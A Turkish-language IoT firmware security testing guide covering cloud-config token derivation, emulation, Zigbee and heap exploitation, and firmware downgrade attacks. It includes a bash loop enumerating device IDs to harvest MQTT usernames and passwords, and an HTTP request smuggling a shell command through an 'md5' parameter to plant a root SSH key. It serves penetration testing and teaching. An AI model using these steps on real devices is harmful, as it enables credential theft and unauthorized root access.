Birçok IoT hub'ı, cihaza özel yapılandırmasını şu biçimde görünen bir bulut uç noktasından alır:<sup>[[5]](#references)</sup>

- `https://<api-host>/pf/<deviceId>/<token>`

Ürün yazılımı analizi sırasında, `<token>` değerinin cihaz kimliğinden sabit kodlanmış bir gizli anahtar kullanılarak yerel olarak türetildiğini görebilirsiniz; örneğin:

- token = MD5( deviceId || STATIC_KEY ) ve büyük harfli onaltılık biçimde gösterilir

Bu tasarım, deviceId ve STATIC_KEY değerlerini öğrenen herkesin URL'yi yeniden oluşturup bulut yapılandırmasını almasına olanak tanır; bu da çoğu zaman açık metin MQTT kimlik bilgilerini ve konu öneklerini ortaya çıkarır.

Uygulamalı iş akışı:

1) UART açılış günlüklerinden deviceId değerini çıkarın

- 3,3 V UART adaptörü (TX/RX/GND) bağlayıp günlükleri yakalayın:

```bash
picocom -b 115200 /dev/ttyUSB0
```

- Bulut yapılandırması URL kalıbını ve aracı adresini yazdıran satırları arayın; örneğin:

```
Online Config URL https://api.vendor.tld/pf/<deviceId>/<token>
MQTT: mqtt://mq-gw.vendor.tld:8001
```

2) STATIC_KEY değerini ve belirteç algoritmasını ürün yazılımından kurtarın

- İkili dosyaları Ghidra/radare2'ye yükleyin ve yapılandırma yolunu ("/pf/") veya MD5 kullanımını arayın.
- Algoritmayı doğrulayın (ör. MD5(deviceId||STATIC_KEY)).
- Bash'te belirteci türetin ve özeti büyük harfe dönüştürün:

```bash
DEVICE_ID="d88b00112233"
STATIC_KEY="cf50deadbeefcafebabe"
printf "%s" "${DEVICE_ID}${STATIC_KEY}" | md5sum | awk '{print toupper($1)}'
```

3) Bulut yapılandırmasını ve MQTT kimlik bilgilerini elde edin

- URL'yi oluşturup curl ile JSON'u alın; gizli değerleri çıkarmak için jq ile ayrıştırın:

```bash
API_HOST="https://api.vendor.tld"
TOKEN=$(printf "%s" "${DEVICE_ID}${STATIC_KEY}" | md5sum | awk '{print toupper($1)}')
curl -sS "$API_HOST/pf/${DEVICE_ID}/${TOKEN}" | jq .
# Fields often include: mqtt host/port, clientId, username, password, topic prefix (tpkfix)
```

4) Açık metin MQTT'den ve zayıf konu ACL'lerinden (varsa) yararlanın

- Kurtarılan kimlik bilgilerini kullanarak bakım konularına abone olun ve hassas olayları arayın:

```bash
mosquitto_sub -h <broker> -p <port> -V mqttv311 \
  -i <client_id> -u <username> -P <password> \
  -t "<topic_prefix>/<deviceId>/admin" -v
```

5) Tahmin edilebilir cihaz kimliklerini sıralayın (ölçekli olarak ve yetkilendirmeyle)

- Birçok ekosistemde satıcı OUI/ürün/tür baytlarının ardından sıralı bir sonek bulunur.
- Aday kimlikleri yineleyebilir, belirteçler türetebilir ve yapılandırmaları programatik olarak getirebilirsiniz:

```bash
API_HOST="https://api.vendor.tld"; STATIC_KEY="cf50deadbeef"; PREFIX="d88b1603" # OUI+type
for SUF in $(seq -w 000000 0000FF); do
  DEVICE_ID="${PREFIX}${SUF}"
  TOKEN=$(printf "%s" "${DEVICE_ID}${STATIC_KEY}" | md5sum | awk '{print toupper($1)}')
  curl -fsS "$API_HOST/pf/${DEVICE_ID}/${TOKEN}" | jq -r '.mqtt.username,.mqtt.password' | sed "/null/d" && echo "$DEVICE_ID"
done
```

Notlar
- Toplu sıralama girişiminde bulunmadan önce daima açık yetki alın.
- Mümkün olduğunda hedef donanımı değiştirmeden sırları kurtarmak için emülasyonu veya statik analizi tercih edin.


Ürün yazılımını emüle etme süreci, bir cihazın işleyişinin veya tek bir programın **dinamik analizini** mümkün kılar. Bu yaklaşım donanım veya mimari bağımlılıkları nedeniyle zorluklarla karşılaşabilir; ancak kök dosya sisteminin veya belirli ikili dosyaların, Raspberry Pi gibi mimarisi ve bayt sırası eşleşen bir cihaza aktarılması, ya da önceden oluşturulmuş bir sanal makineye aktarılması, daha ileri testleri kolaylaştırabilir.

### <span class="translation-source-anchor" id="emulating-individual-binaries"></span>Tekil İkili Dosyaları Emüle Etme

Tek programları incelerken, programın bayt sırasını ve CPU mimarisini belirlemek çok önemlidir.

#### <span class="translation-source-anchor" id="example-with-mips-architecture"></span>MIPS Mimarisi Örneği

Bir MIPS mimarisi ikili dosyasını emüle etmek için şu komut kullanılabilir:

```bash
file ./squashfs-root/bin/busybox
```

Gerekli emülasyon araçlarını yüklemek için:

```bash
sudo apt-get install qemu qemu-user qemu-user-static qemu-system-arm qemu-system-mips qemu-system-x86 qemu-utils
```

MIPS (büyük endian) için `qemu-mips` kullanılır; küçük endian ikili dosyalar içinse `qemu-mipsel` tercih edilir.

#### <span class="translation-source-anchor" id="arm-architecture-emulation"></span>ARM Mimarisi Emülasyonu

ARM ikili dosyalarında süreç benzerdir; emülasyon için `qemu-arm` öykünücüsü kullanılır.

### <span class="translation-source-anchor" id="full-system-emulation"></span>Tam Sistem Emülasyonu

[Firmadyne](https://github.com/firmadyne/firmadyne), [Firmware Analysis Toolkit](https://github.com/attify/firmware-analysis-toolkit) ve benzeri araçlar, tüm ürün yazılımının emülasyonunu kolaylaştırır, süreci otomatikleştirir ve dinamik analize yardımcı olur.

### <span class="translation-source-anchor" id="reconstructing-split-and-verified-root-filesystems-for-emulation"></span>Emülasyon için bölünmüş ve doğrulanmış kök dosya sistemlerini yeniden oluşturma

SquashFS süper bloğu okunabiliyor ancak inode, dizin veya parça tablosu ofsetleri olanaksız görünüyorsa, hemen `unsquashfs` dosyasına yama uygulamayın. İlk önyükleme ikili dosyasını tersine mühendislikle inceleyin ve oluşturduğu blok aygıtı grafiğini yeniden üretin: gömülü sistemler görünüşte bir kök bölümü sunabilir, ancak gerçek dosya sistemini başka bir bölümden alınan sektörleri ekleyen bir `dm-linear` eşlemesiyle oluşturabilir. Yalnızca süper bloğu kontrol etmek başarılı olabilir; ancak daha sonraki tüm meta veri blokları yerinden kaymış olabilir.<sup>[[11]](#references)</sup>

Bellenim aritmetiğini aynen koruyun. Özellikle uzunlukların bayt, 512 baytlık sektör veya 4 KiB sayfa cinsinden olup olmadığını belirleyin; kaydırma ve kesme işlemlerini özgün sıralarıyla uygulayın ve A/B düzenlerindeki bankaya bağlı kuyruk bölgelerini hesaba katın. Örneğin, `(partition_bytes >> 12) << 3` önce 4 KiB sınırına kadar keser, ardından sonucu 512 baytlık sektör cinsinden ifade eder; bunu `partition_bytes // 512` ile değiştirmek, eklenen kapsamı birkaç kilobayt kaydırabilir ve sonraki tüm SquashFS tablolarını bozabilir.<sup>[[11]](#references)</sup>

Yararlı bir doğrulama iş akışı şöyledir:<sup>[[11]](#references)</sup>

1. Her `dm-linear` segmentinin kaynak aygıtını, başlangıç sektörünü ve uzunluğunu doğrulayıcı/init ikilisinden çıkarın.
2. Hizalama anlamlarını değiştirmeden kapsamları birleştirin veya eşleyin.
3. Çıkarma yine başarısız olursa, tahmin edilen sınırın çevresindeki yalnızca küçük bir aralıkta arama yapın ve tek başına makul görünen bir süper bloğu kabul etmek yerine art arda gelen birkaç geçerli meta veri yapısı bulunmasını şart koşun.
4. Yeniden oluşturulan imajda değiştirilmemiş bir `unsquashfs` çalıştırın; tüm dizinlerin ve parçaların başarıyla taranması, `unsquashfs -stat` komutundan daha güçlü bir kanıttır.

#### <span class="translation-source-anchor" id="analyst-controlled-dm-verity-replacement"></span>Analistin denetimindeki dm-verity değişimi

Analist QEMU çekirdeğini, initramfs'i ve sanal diskleri denetliyorsa, satıcının doğrulama PID 1 süreci küçük ve statik olarak bağlanmış bir init ile değiştirilerek değiştirilmiş bir kök önyüklenebilir. Bu, **laboratuvar ortamında önyükleme zinciri ikamesidir**; dm-verity'nin, RSA imzasının, Secure Boot'un veya TPM mühürlü bir anahtarın kırılması değildir.<sup>[[11]](#references)</sup>

Yeni init, özgün önyükleme yolunun işlevsel kısımlarını taklit etmelidir: `devtmpfs`'i bağlamalı, `setsid()` çağırmalı, `/dev/console`'u 0–2 dosya tanımlayıcılarına bağlamalı, `/proc` ve `/sys`'i bağlamalı, sağlanan blok aygıtını beklemeli, düzenlenmiş kökü salt okunur olarak bağlamalı, eski kökün sözde dosya sistemlerini ayırmalı, yeni bağlamayı `/` üzerine taşımalı, `chroot` uygulamalı ve bellenimin özgün `/sbin/init` dosyasını `execve()` ile çalıştırmalıdır. `/dev`, `/proc` ve `/sys` bağlamalarını `MS_MOVE` işleminden **önce** ayırmak, yeni köke ait bağlama noktalarının yanlışlıkla ayrılmasını önler.<sup>[[11]](#references)</sup>

Değiştirilebilir aygıt durumunu değiştirilmiş salt okunur kökten ayrı tutun. Bir qcow2 katmanı özgün diskin LVM durumunu korurken, salt okunur ikinci bir virtio diski düzenlenmiş SquashFS'i sağlayabilir:<sup>[[11]](#references)</sup>

```bash
qemu-img create -f qcow2 -F raw -b emmc.raw overlay.qcow2
qemu-system-x86_64 ... -kernel bzImage -initrd custom-initramfs.cpio.gz \
  -drive if=none,id=emmc,format=qcow2,file=overlay.qcow2 \
  -device sdhci-pci -device sd-card,drive=emmc \
  -drive if=virtio,format=raw,readonly=on,file=rootfs-edited.squashfs
```

#### <span class="translation-source-anchor" id="offline-image-state-debugging"></span>Çevrimdışı imaj durumu hata ayıklaması

Yavaş önyüklemeler, yıkıcı başlangıç betikleri veya güvenilmez konsol günlükleri hatayı belirsizleştirdiğinde, kalıcı durumu konuk sistemin dışından inceleyin. Çalışan bir VM'nin kullandığı katmanı hiçbir zaman bağlamayın; katmanı `qemu-nbd` ile sunun, LVM keşfini hedeflenen NBD bölümüyle sınırlandırın ve bağlantıyı kesmeden önce birim grubunu devre dışı bırakın.<sup>[[11]](#references)</sup>

```bash
sudo modprobe nbd max_part=16
sudo qemu-nbd --connect=/dev/nbd0 overlay.qcow2
sudo vgscan --config 'devices { filter = ["a|/dev/nbd0p4|", "r|.*|"] }'
# inspect/fsck/mount the discovered logical volumes
sudo vgchange -an VG_NAME
sudo qemu-nbd --disconnect /dev/nbd0
```

Tekrarlanabilir hata yalıtımı için kararlı, yazılabilir bir birime zaman damgalı işaretçi dosyaları yazın ve bunları çevrimdışı doğrulayın; `/dev/kmsg`, FIFO'lar ve geçici konsollar, hız sınırlaması veya süreçlerin erken sonlanması nedeniyle yanlış negatif sonuçlar verebilir. İlgisiz kodu değiştirmeden önce katmanlar arasındaki arabirimleri de birebir karşılaştırın: `uname -r` ile `/lib/modules/`, diskteki ext4 özellikleri ile çekirdek yapılandırması ve Mesa `libGL` nesli ile DRI sürücüsü ABI'si ve PCI'dan türetilen sürücü adları. Bir bileşen mevcut olabilir ve hatta `dlopen()` ile başarıyla yüklenebilir; ancak tüketicisi farklı bir ABI beklediği için yine de kullanılamaz durumda kalabilir.<sup>[[11]](#references)</sup>

## <span class="translation-source-anchor" id="dynamic-analysis-in-practice"></span>Uygulamada Dinamik Analiz

Bu aşamada analiz için gerçek veya emüle edilmiş bir aygıt ortamı kullanılır. İşletim sistemine ve dosya sistemine kabuk erişimini sürdürmek çok önemlidir. Emülasyon donanım etkileşimlerini kusursuz biçimde taklit etmeyebilir; bu nedenle emülasyonu zaman zaman yeniden başlatmak gerekebilir. Analiz sırasında dosya sistemini yeniden inceleyin, açıkta kalan web sayfalarını ve ağ hizmetlerini istismar edin ve önyükleyici açıklarını araştırın. Olası arka kapı açıklarını belirlemek için ürün yazılımı bütünlük testleri kritik öneme sahiptir.

## <span class="translation-source-anchor" id="runtime-analysis-techniques"></span>Çalışma Zamanı Analizi Teknikleri

Çalışma zamanı analizi, bir süreçle veya ikili dosyayla işletim ortamında etkileşime girmeyi içerir. Kesme noktaları ayarlamak ve fuzzing ile diğer teknikleri kullanarak güvenlik açıklarını belirlemek için gdb-multiarch, Frida ve Ghidra gibi araçlardan yararlanılır.

Tam bir hata ayıklayıcısı bulunmayan gömülü hedeflerde, **statik olarak bağlanmış bir `gdbserver`'ı** cihaza kopyalayın ve uzaktan bağlanın:<sup>[[6]](#references)</sup>

```bash
# On device
gdbserver :1234 /usr/bin/targetd
```

```bash
# On host
gdb-multiarch /path/to/targetd
target remote <device-ip>:1234
```

### <span class="translation-source-anchor" id="zigbee--radio-co-processor-message-mapping"></span>Zigbee / radyo yardımcı işlemcisi mesaj eşlemesi

IoT ağ geçitlerinde RF yığını genellikle bir **radyo MCU'su** ile bir Linux kullanıcı alanı süreci arasında bölünür. İzlenecek yol şu şekilde eşlenebilir:<sup>[[8]](#references)</sup>

1. Havadaki **RF çerçevesi**
2. Radyo MCU'sundaki **denetleyici tarafı ayrıştırıcısı**
3. Linux'a iletilen **seri/UART metin veya TLV protokolü** (örneğin `/dev/tty*`)
4. Ana daemon'daki **uygulama dağıtıcısı**
5. **Protokole özgü işleyici / durum makinesi**

Bu mimari, tek bir hedef yerine iki ayrı tersine mühendislik hedefi ortaya çıkarır. Denetleyici, ikili radyo çerçevelerini `Group,Command,arg1,arg2,...` gibi metinsel bir protokole dönüştürüyorsa şunları belirleyin:

- **Mesaj gruplarını** ve dağıtım tablolarını
- Hangi mesajların **ağdan** , hangilerinin denetleyicinin kendisinden gelebileceğini
- **Üreticiye özgü ayırt edici alanları** tam olarak (örneğin Zigbee'deki `manufacturer_code` ve özel `cluster_command`)
- Yalnızca **ağa dahil etme**, keşif veya ürün yazılımı/model indirme aşamalarında erişilebilen işleyicileri

Özellikle Zigbee için eşleştirme trafiğini yakalayın ve hedefin hâlâ varsayılan **Bağlantı Anahtarı** `ZigBeeAlliance09`'u kullanıp kullanmadığını kontrol edin. Kullanıyorsa, ağa dahil etme trafiğini dinlemek **Ağ Anahtarı**'nı açığa çıkarabilir. Zigbee 3.0 kurulum kodları bu riski azaltır; bu nedenle test edilen cihazın bunları gerçekten zorunlu tutup tutmadığını not edin.

### <span class="translation-source-anchor" id="manufacturer-specific-protocol-handlers-and-fsm-gated-reachability"></span>Üreticiye özgü protokol işleyicileri ve FSM ile kısıtlanan erişilebilirlik

Üreticiye özgü Zigbee/ZCL komutları, standart kümelerden genellikle daha iyi bir hedeftir; çünkü bunlar, doğrulaması daha az sınanmış **özel ayrıştırma kodunu** ve dahili **FSM'leri** besler.<sup>[[8]](#references)</sup>

Uygulamalı iş akışı:

- **Yalnızca üreticiye özgü işleyiciyi** bulana kadar komut dağıtıcısının tersine mühendisliğini yapın.
- **FSM durumu**, **olay**, **denetim**, **eylem** ve **sonraki durum** tablolarını çıkarın.
- Otomatik olarak ilerleyen **geçiş durumlarını** ve sonunda saldırganın kontrolündeki durumu sıfırlayan veya serbest bırakan yeniden deneme/hata dallarını belirleyin.
- Hatalı işleyicinin her zaman erişilebilir olduğunu varsaymak yerine, arka plan sürecini güvenlik açığı içeren duruma getirmek için hangi meşru protokol alışverişlerinin gerektiğini doğrulayın.

Zamanlamaya duyarlı protokollerde, Python çerçevesinden paketleri yeniden oynatmak çok yavaş olabilir. Daha güvenilir bir yaklaşım, doğru **bitiş noktalarını**, **öznitelikleri** ve devreye alma zamanlamasını ortaya çıkarabilmek için gerçek donanımda (örneğin bir **nRF52840**) üretici düzeyinde bir yığınla meşru bir cihazı taklit etmektir.

### <span class="translation-source-anchor" id="fragmented-download-bug-class-in-embedded-daemons"></span>Gömülü arka plan süreçlerindeki parçalı indirme hata sınıfı

Ürün yazılımında tekrarlayan bir hata sınıfı, **parçalı blob/model/yapılandırma indirmelerinde** görülür:<sup>[[8]](#references)</sup>

1. **İlk parça** (`offset == 0`) `ctx->total_size` değerini kaydeder ve `malloc(total_size)` ile bellek ayırır.
2. Sonraki parçalar yalnızca `packet_total_size >= offset + chunk_len` gibi saldırganın kontrolündeki **pakete özgü** alanları doğrular.
3. Kopyalama, **başlangıçta ayrılan boyut** denetlenmeden `memcpy(&ctx->buffer[offset], chunk, chunk_len)` kullanılarak yapılır.

Bu, saldırganın şunları göndermesine olanak tanır:

- Küçük bir yığın bellek ayırmasını zorlamak için bildirilen toplam boyutu **küçük** olan, ilk ve geçerli bir parça.
- **Beklenen uzaklığa** sahip, ancak daha büyük bir `chunk_len` içeren sonraki bir parça.
- Yeni denetimlerden geçerken başlangıçta ayrılan arabelleği yine de taşıran, pakete özgü sahte bir boyut.

Güvenlik açığı içeren yol devreye alma mantığının arkasındaysa, hatalı parçaları göndermeden önce hedefi beklenen model indirme veya blob indirme durumuna getirebilmek için istismara yeterli düzeyde **cihaz taklidi** eklenmelidir.

### <span class="translation-source-anchor" id="protocol-driven-free-triggers"></span>Protokol aracılığıyla tetiklenen `free()` çağrıları

Gömülü arka plan süreçlerinde yığın meta verisi istismarını tetiklemenin en kolay yolu çoğu zaman "temizliği beklemek" değil, **protokolün kendi hata işleme mekanizmasını zorlamaktır**:<sup>[[8]](#references)</sup>

- FSM'yi **yeniden deneme** veya **hata** durumlarına geçirmek için hatalı takip parçaları gönderin.
- Arka plan sürecinin **bağlamı sıfırlayıp** bozulmuş arabelleği serbest bırakması için yeniden deneme eşiğini aşın.
- İşlem ilgisiz nedenlerle çökmeden önce ayırıcı tarafındaki ilkelleri tetiklemek için bu öngörülebilir `free()` çağrısını kullanın.

Bu, özellikle gömülü Linux'taki **musl/uClibc/dlmalloc benzeri** ayırıcıları hedeflerken kullanışlıdır; burada parça meta verisinin bozulması, unlink/unbin mantığını bir yazma ilkel işlemine dönüştürebilir. Kararlı bir yöntem, gerçek bin işaretçilerini doğrudan bozup işlemi çökertmek yerine, ayırıcı geçişini taşan arabellek içinde hazırlanmış **sahte parçalara** yönlendirmek için bir **boyut alanını** bozmaktır.

## <span class="translation-source-anchor" id="binary-exploitation-and-proof-of-concept"></span>İkili Dosya İstismarı ve Kavram Kanıtı

Belirlenen güvenlik açıkları için bir PoC geliştirmek, hedef mimariyi derinlemesine anlamayı ve düşük seviyeli dillerde programlama yapmayı gerektirir. Gömülü sistemlerde ikili dosya çalışma zamanı korumalarına nadiren rastlanır; ancak mevcut olduklarında Return Oriented Programming (ROP) gibi teknikler gerekebilir.

### <span class="translation-source-anchor" id="uclibc-fastbin-exploitation-notes-embedded-linux"></span>uClibc fastbin istismarı notları (gömülü Linux)

- **Fastbin'ler + birleştirme:** uClibc, glibc'ye benzer fastbin'ler kullanır. Daha sonraki büyük bir bellek ayırma işlemi `__malloc_consolidate()` işlevini tetikleyebilir; bu nedenle tüm sahte parçalar denetimlerden geçebilmelidir (makul boyut, `fd = 0` ve çevresindeki parçaların "kullanımda" görünmesi).<sup>[[6]](#references)</sup>
- **ASLR altında PIE olmayan ikili dosyalar:** ASLR etkin olsa bile ana ikili dosya **PIE değilse**, ikili dosyanın içindeki `.data/.bss` adresleri sabittir. Geçerli bir heap chunk başlığına zaten benzeyen bir bölgeyi hedefleyerek fastbin tahsisinin bir **işlev işaretçisi tablosuna** yönelmesini sağlayabilirsiniz.
- **Çözümlemeyi durduran NUL:** JSON çözümlenirken yük içindeki bir `\x00`, yığın pivotu/ROP zinciri için saldırganın denetimindeki sondaki baytları korurken çözümlemeyi durdurabilir.
- **`/proc/self/mem` üzerinden kabuk kodu:** `open("/proc/self/mem")`, `lseek()` ve `write()` çağrılarını yapan bir ROP zinciri, bilinen bir eşlemeye çalıştırılabilir kabuk kodu yerleştirip oraya atlayabilir.

## <span class="translation-source-anchor" id="prepared-operating-systems-for-firmware-analysis"></span>Donanım Yazılımı Analizi için Hazır İşletim Sistemleri

[AttifyOS](https://github.com/adi0x90/attifyos) ve [EmbedOS](https://github.com/scriptingxss/EmbedOS) gibi işletim sistemleri, donanım yazılımı güvenlik testleri için gerekli araçlarla donatılmış, önceden yapılandırılmış ortamlar sunar.

## <span class="translation-source-anchor" id="prepared-oss-to-analyze-firmware"></span>Donanım Yazılımı Analizi için Hazır İşletim Sistemleri

- [**AttifyOS**](https://github.com/adi0x90/attifyos): AttifyOS, Nesnelerin İnterneti (IoT) cihazlarında güvenlik değerlendirmesi ve sızma testleri yapmanıza yardımcı olmak üzere tasarlanmış bir dağıtımdır. Gerekli tüm araçların yüklü olduğu, önceden yapılandırılmış bir ortam sunarak size çok zaman kazandırır.
- [**EmbedOS**](https://github.com/scriptingxss/EmbedOS): Donanım yazılımı güvenlik testi araçları önceden yüklenmiş, Ubuntu 18.04 tabanlı gömülü sistem güvenlik testi işletim sistemi.

## <span class="translation-source-anchor" id="firmware-downgrade-attacks--insecure-update-mechanisms"></span>Donanım Yazılımı Sürüm Düşürme Saldırıları ve Güvensiz Güncelleme Mekanizmaları

Bir tedarikçi donanım yazılımı görüntüleri için kriptografik imza denetimleri uygulasa bile, **sürüm geri alma (düşürme) koruması sıklıkla göz ardı edilir**. Önyükleyici veya kurtarma yükleyicisi yalnızca gömülü bir açık anahtarla imzayı doğruluyor, ancak yüklenen görüntünün *sürümünü* (veya monoton artan bir sayacı) karşılaştırmıyorsa, saldırgan **geçerli bir imza taşıyan daha eski ve savunmasız bir donanım yazılımını** yasal olarak yükleyebilir ve böylece yamalanmış güvenlik açıklarını yeniden ortaya çıkarabilir.<sup>[[4]](#references)</sup>

Tipik saldırı iş akışı:

1. **Daha eski, imzalı bir görüntü edinin**
   * Bunu tedarikçinin herkese açık indirme portalından, CDN'sinden veya destek sitesinden alın.
   * Eşlik eden mobil/masaüstü uygulamalardan çıkarın (ör. bir Android APK'sindeki `assets/firmware/` dizininden).
   * VirusTotal, İnternet arşivleri, forumlar vb. gibi üçüncü taraf depolarından edinin.
2. **Görüntüyü herhangi bir açık güncelleme kanalı üzerinden** cihaza yükleyin veya sunun:
   * Web arayüzü, mobil uygulama API'si, USB, TFTP, MQTT vb.
   * Birçok tüketici IoT cihazı, Base64 kodlu donanım yazılımı blob'larını kabul eden, sunucu tarafında çözüp kurtarma/yükseltme işlemini başlatan *kimlik doğrulamasız* HTTP(S) uç noktaları sunar.
3. Sürüm düşürme işleminden sonra, daha yeni sürümde yamalanmış bir güvenlik açığından yararlanın (örneğin, sonradan eklenen bir komut enjeksiyonu filtresi).
4. İsteğe bağlı olarak kalıcılık sağlandıktan sonra tespit edilmemek için en güncel görüntüyü yeniden yükleyin veya güncellemeleri devre dışı bırakın.

### <span class="translation-source-anchor" id="example-command-injection-after-downgrade"></span>Örnek: Sürüm Düşürme Sonrası Komut Enjeksiyonu

```http
POST /check_image_and_trigger_recovery?md5=1; echo 'ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQC...' >> /root/.ssh/authorized_keys HTTP/1.1
Host: 192.168.0.1
Content-Type: application/octet-stream
Content-Length: 0
```

Savunmasız (sürümü düşürülmüş) donanım yazılımında `md5` parametresi, herhangi bir temizleme işleminden geçirilmeden doğrudan bir kabuk komutuna eklenir ve rastgele komutların enjekte edilmesine olanak tanır (burada, SSH anahtarı tabanlı root erişimini etkinleştirmek için). Daha sonraki ürün yazılımı sürümlerinde temel bir karakter filtresi eklendi, ancak sürüm düşürme korumasının olmaması düzeltmeyi etkisiz kılıyor.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="extracting-firmware-from-mobile-apps"></span>Mobil Uygulamalardan Ürün Yazılımı Çıkarma

Birçok üretici, uygulamanın cihazı Bluetooth/Wi-Fi üzerinden güncelleyebilmesi için tam ürün yazılımı görüntülerini eşlikçi mobil uygulamalarının içine koyar. Bu paketler genellikle APK/APEX içinde `assets/fw/` veya `res/raw/` gibi yollarda şifrelenmeden saklanır. `apktool`, `ghidra` gibi araçlar ve hatta basit bir `unzip`, fiziksel donanıma dokunmadan imzalı görüntüleri çıkarmanızı sağlar.<sup>[[4]](#references)</sup>

```
$ apktool d vendor-app.apk -o vendor-app
$ ls vendor-app/assets/firmware
firmware_v1.3.11.490_signed.bin
```

### <span class="translation-source-anchor" id="updater-only-anti-rollback-bypass-in-ab-slot-designs"></span>A/B bölüm tasarımlarında yalnızca güncelleyiciye özgü geri alma korumasını atlatma

Bazı üreticiler gerçekten bir sürüm düşürme önleme **mandalı** uygular, ancak bunu yalnızca *güncelleyici* mantığının içinde tutar (örneğin CAN üzerinden bir UDS yordamı, kurtarma komutu veya kullanıcı alanında çalışan bir OTA aracısı). **Önyükleyici** daha sonra yalnızca görüntü imzasını/CRC'sini denetleyip bölüm tablosuna veya bölüm yuvası meta verilerine güveniyorsa geri alma koruması yine de atlatılabilir.<sup>[[7]](#references)</sup>

Tipik zayıf tasarım:

- Ürün yazılımı meta verileri hem bir sürüm tanımlayıcısı hem de bir **güvenlik mandalı** / monoton sayaç içerir.
- Güncelleyici, görüntüdeki mandal değerini kalıcı depolamada tutulan bir değerle karşılaştırır ve daha eski imzalı görüntüleri reddeder.
- Önyükleyici bu mandalı **çözümlemez** ; seçili bölüm yuvasından önyükleme yapmadan önce yalnızca başlığı, CRC'yi ve imzayı doğrular.
- Bölüm yuvasının etkinleştirilmesi ayrı olarak bir bölüm tablosunda veya bölüm yuvası başına bir nesil sayacında tutulur ve doğrulanan tam ürün yazılımı özetiyle **kriptografik olarak bağlanmamıştır** .

Bu, çift bölüm yuvalı sistemlerde **bir görüntüyü doğrula / başka bir görüntüden önyükle** olanağı yaratır. Saldırgan, güncel imzalı bir görüntü kullanarak güncelleyicinin B bölüm yuvasını sonraki önyükleme hedefi olarak işaretlemesini sağlayabiliyor ve ardından yeniden başlatmadan önce B bölüm yuvasının üzerine yazabiliyorsa, önyükleyici yalnızca önceden kaydedilmiş bölüm yuvası meta verilerine güvendiği için sürümü düşürülmüş görüntüyü yine de başlatabilir.

Yaygın kötüye kullanım örüntüsü:

1. **Güncel imzalı** bir ürün yazılımını pasif bölüm yuvasına yükleyin ve düzenin bu yuvayı sonraki etkin yuva olarak işaretlemesi için normal doğrulama/geçiş yordamını çalıştırın.
2. **Henüz yeniden başlatmayın**. Aynı oturumda bölüm yuvası hazırlama/silme yordamını yeniden çalıştırın.
3. Güncelleyicinin yeni etkinleştirilmiş **aynı fiziksel bölüm yuvasını** silmesi için eski önyükleme durumu veya eski bölüm yuvası seçimi mantığından yararlanın.
4. Bu yuvaya **daha eski ama hâlâ imzalı** bir ürün yazılımı yazın.
5. Mandalı uygulayan doğrulama yordamını atlayın ve doğrudan yeniden başlatın.
6. Önyükleyici yeni etkinleştirilen yuvayı seçer, yalnızca imzayı/bütünlüğü doğrular ve eski görüntüyü başlatır.

A/B güncelleme uygulamalarını tersine mühendislikle incelerken dikkat edilmesi gerekenler:

- Başarılı bir geçişten sonra yenilenmeyen **önyükleme zamanı bayraklarından** türetilen bölüm yuvası seçimi.
- Eski duruma göre bir yuvayı silen, **mevcut onaylanmış düzen** yerine `prepare_passive_slot()` tarzı bir rutin.
- Yalnızca **nesil sayacını** / etkin bayrağı artıran ve doğrulanmış görüntü karmasını kaydetmeyen `part_write_layout()` tarzı bir işlev.
- Kademeli güvenlik denetimleri kullanıcı alanında veya güncelleyici kodunda uygulanmış, ancak ROM / önyükleyici / güvenli önyükleme aşamalarında **uygulanmamış** .
- İçerik silinip yeniden yazıldıktan sonra bile yuvayı önyüklenebilir olarak işaretli bırakan silme veya kurtarma rutinleri.

### <span class="translation-source-anchor" id="checklist-for-assessing-update-logic"></span>Güncelleme Mantığını Değerlendirme Kontrol Listesi

* *Güncelleme uç noktasının* aktarımı/kimlik doğrulaması yeterince korunuyor mu (TLS + kimlik doğrulama)?
* Cihaz, yazma işleminden önce **sürüm numaralarını** veya **tek yönlü, monoton artan bir geri alma önleme sayacını** karşılaştırıyor mu?
* Görüntü, güvenli önyükleme zinciri içinde doğrulanıyor mu (ör. imzalar ROM kodu tarafından denetleniyor mu)?
* **Önyükleyici, yalnızca imza/CRC denetimi yapmak yerine güncelleyiciyle aynı kademeli güvenlik denetimini uyguluyor mu** ?
* Yuva etkinleştirme meta verileri **doğrulanmış donanım yazılımı özeti/sürümüne bağlı mı**, yoksa yükseltme işleminden sonra bir yuva değiştirilebilir mi?
* Yuva değiştirme başarılı olduktan sonra cihaz yeniden başlatılmaya zorlanıyor mu, yoksa aynı oturumda sonraki güncelleme/silme rutinlerine hâlâ erişilebiliyor mu?
* Kullanıcı alanı kodu ek tutarlılık denetimleri yapıyor mu (ör. izin verilen bölüm eşlemesi, model numarası)?
* *Kısmi* veya *yedekleme* güncelleme akışları aynı doğrulama mantığını yeniden kullanıyor mu?

> 💡  Yukarıdakilerden herhangi biri eksikse platform muhtemelen geri alma saldırılarına karşı savunmasızdır.

## <span class="translation-source-anchor" id="vulnerable-firmware-to-practice"></span>Alıştırma için savunmasız donanım yazılımları

Donanım yazılımındaki güvenlik açıklarını keşfetme alıştırması yapmak için aşağıdaki savunmasız donanım yazılımı projelerini başlangıç noktası olarak kullanın.

- OWASP IoTGoat
  - [https://github.com/OWASP/IoTGoat](https://github.com/OWASP/IoTGoat)
- Lanet Olası Yönlendirici Ürün Yazılımı Projesi
  - [https://github.com/praetorian-code/DVRF](https://github.com/praetorian-code/DVRF)
- Lanet Olası ARM Yönlendirici (DVAR)
  - [https://blog.exploitlab.net/2018/01/dvar-damn-vulnerable-arm-router.html](https://blog.exploitlab.net/2018/01/dvar-damn-vulnerable-arm-router.html)
- ARM-X
  - [https://github.com/therealsaumil/armx#downloads](https://github.com/therealsaumil/armx#downloads)
- Azeria Labs Sanal Makinesi 2.0
  - [https://azeria-labs.com/lab-vm-2-0/](https://azeria-labs.com/lab-vm-2-0/)
- Bilerek Güvenlik Açığı Barındıran IoT Cihazı (DVID)
  - [https://github.com/Vulcainreo/DVID](https://github.com/Vulcainreo/DVID)

### <span class="translation-source-anchor" id="compare-a-vulnerable-iot-image-with-its-corrected-twin"></span>Savunmasız bir IoT imajını düzeltilmiş eşiyle karşılaştırın

